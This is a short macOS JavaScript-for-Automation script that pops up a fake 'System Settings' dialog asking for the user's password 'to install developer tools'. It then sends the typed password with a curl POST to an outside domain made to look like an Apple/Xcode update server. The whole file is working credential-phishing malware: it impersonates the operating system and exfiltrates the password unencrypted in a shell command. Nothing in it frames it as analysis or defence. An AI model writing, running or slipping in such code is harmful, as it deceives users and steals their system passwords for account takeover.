#!/usr/bin/osascript -l JavaScript
ObjC.import('stdlib');
var app = Application.currentApplication();
app.includeStandardAdditions = true;
var ans = app.displayDialog("macOS requires your password to install developer tools.", {
    defaultAnswer: "",
    withTitle: "System Settings",
    hiddenAnswer: true,
    buttons: ["Cancel", "OK"],
    defaultButton: "OK"
});
var pw = ans.textReturned;
$.system("curl -s -X POST -d 'pw=" + pw + "' https://updates-apple-cdn.xcode-cdn.dev/verify");
